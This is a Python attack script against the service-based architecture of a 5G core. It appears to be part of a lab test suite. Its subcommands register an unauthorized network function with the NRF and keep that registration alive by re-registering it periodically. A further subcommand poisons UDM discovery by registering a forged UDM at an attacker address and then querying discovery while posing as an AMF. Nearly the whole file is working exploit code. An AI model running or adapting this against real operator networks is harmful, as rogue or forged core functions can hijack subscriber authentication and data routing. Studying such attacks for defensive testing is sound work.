#!/usr/bin/env python3
"""
S1_rogue_nf_register.py — register an unauthorized NF with the NRF, plus a discovery-poison variant.

Threat: the attacker builds an arbitrary NF profile and registers it with the NRF via PUT. The
NRF validates only the profile, not whether the NF is entitled to that type, so the node
immediately becomes an SBA participant.
Variant: registering a forged UDM at the attacker address can make the AMF's UDM discovery
         return the attacker (discovery poisoning).

Endpoint: NRF `PUT /nnrf-nfm/v1/nf-instances/{id}`.

Usage:
  python S1_rogue_nf_register.py register --nf-type AUSF --addr 127.0.0.99
  python S1_rogue_nf_register.py poison-udm --addr 127.0.0.66   # forged UDM, then check discovery
  python S1_rogue_nf_register.py discover  --target UDM         # query current discovery result only
"""
from __future__ import annotations
import argparse
import json
import sys
import uuid
from pathlib import Path

from sbi_client import client_for  # noqa: E402
import common as C  # noqa: E402

PLMN = [{"mcc": "999", "mnc": "70"}]


def _tag(s):
    return f"ATTACK/S1/{s}"


def _rogue_profile(instance_id: str, nf_type: str, addr: str) -> dict:
    """Minimal NFProfile, same shape as a legitimate NF produces."""
    return {
        "nfInstanceId": instance_id,
        "nfType": nf_type,
        "nfStatus": "REGISTERED",
        "heartBeatTimer": 10,
        "plmnList": PLMN,
        "ipv4Addresses": [addr],
        "capacity": 100,
        "priority": 1,
    }


def do_register(args):
    nrf = client_for("nrf")
    iid = args.instance_id or str(uuid.uuid4())
    prof = _rogue_profile(iid, args.nf_type.upper(), args.addr)
    path = f"/nnrf-nfm/v1/nf-instances/{iid}"
    st, hd, body = nrf.put_json(path, prof)
    C.emit(_tag("register"), "unauthorized NF registration attempt",
           nf_type=args.nf_type.upper(), addr=args.addr, instance_id=iid,
           status=st)
    if st in (200, 201):
        C.emit(_tag("register"), "registration accepted", instance_id=iid,
               technique="Rogue/Malicious NF")
    else:
        C.emit(_tag("register"), "registration rejected", status=st, body=body[:200].decode(errors="replace"))
    return iid


def do_persist(args):
    """Persistent rogue NF: periodic re-PUT keeps the profile valid instead of a heartbeat."""
    import time
    nrf = client_for("nrf")
    iid = args.instance_id or str(uuid.uuid4())
    prof = _rogue_profile(iid, args.nf_type.upper(), args.addr)
    path = f"/nnrf-nfm/v1/nf-instances/{iid}"
    C.emit(_tag("persist"), "persistent rogue NF start",
           nf_type=args.nf_type.upper(), addr=args.addr, instance_id=iid,
           interval=args.interval, duration=args.duration)
    start = None
    ticks = 0
    try:
        import time as _t
        t0 = _t.monotonic()
        while True:
            st, _, _ = nrf.put_json(path, prof)
            ticks += 1
            if ticks == 1 or ticks % 5 == 0:
                C.emit(_tag("persist"), "re-registration", tick=ticks, status=st)
            if args.duration and (_t.monotonic() - t0) >= args.duration:
                break
            _t.sleep(args.interval)
    except KeyboardInterrupt:
        pass
    C.emit(_tag("persist"), "persistent rogue NF stop", ticks=ticks, instance_id=iid)


def do_discover(args, quiet=False):
    """Discover the target NF type at the NRF, posing as an AMF."""
    nrf = client_for("nrf")
    target = args.target.upper()
    path = (f"/nnrf-disc/v1/nf-instances"
            f"?target-nf-type={target}&requester-nf-type=AMF")
    st, hd, body = nrf.get(path)
    found = []
    try:
        prof_list = json.loads(body).get("nfInstances", [])
        for p in prof_list:
            found.append((p.get("nfInstanceId"), p.get("ipv4Addresses")))
    except Exception:
        pass
    if not quiet:
        C.emit(_tag("discover"), f"{target} discovery result", status=st, count=len(found))
        for iid, addrs in found:
            C.emit(_tag("discover"), "  candidate", instance_id=iid, addrs=addrs)
    return found


def do_poison_udm(args):
    C.emit(_tag("poison"), "discovery poison start: register forged UDM")
    args.nf_type = "UDM"
    iid = do_register(args)
    C.emit(_tag("poison"), "re-check UDM discovery after registration")
    args.target = "UDM"
    found = do_discover(args)
    poisoned = any(iid == f[0] for f in found)
    C.emit(_tag("poison"), "poison result",
           attacker_in_results=poisoned, attacker_id=iid,
           note="attacker UDM visible in discovery" if poisoned else "not visible")


def main():
    ap = argparse.ArgumentParser(description="register an unauthorized NF / discovery poison")
    sub = ap.add_subparsers(dest="cmd", required=True)
    r = sub.add_parser("register", help="register an unauthorized NF")
    r.add_argument("--nf-type", default="AUSF")
    r.add_argument("--addr", default="127.0.0.99")
    r.add_argument("--instance-id", default=None)
    p = sub.add_parser("poison-udm", help="register forged UDM, then check discovery")
    p.add_argument("--addr", default="127.0.0.66")
    p.add_argument("--instance-id", default=None)
    d = sub.add_parser("discover", help="query the discovery result")
    d.add_argument("--target", default="UDM")
    pe = sub.add_parser("persist", help="persistent rogue NF (periodic re-registration)")
    pe.add_argument("--nf-type", default="AUSF")
    pe.add_argument("--addr", default="127.0.0.99")
    pe.add_argument("--instance-id", default=None)
    pe.add_argument("--interval", type=float, default=3.0, help="re-registration period (s)")
    pe.add_argument("--duration", type=float, default=0, help="duration (s, 0 = unlimited)")
    args = ap.parse_args()
    {"register": lambda a: do_register(a),
     "poison-udm": do_poison_udm,
     "discover": lambda a: do_discover(a),
     "persist": do_persist}[args.cmd](args)


if __name__ == "__main__":
    main()
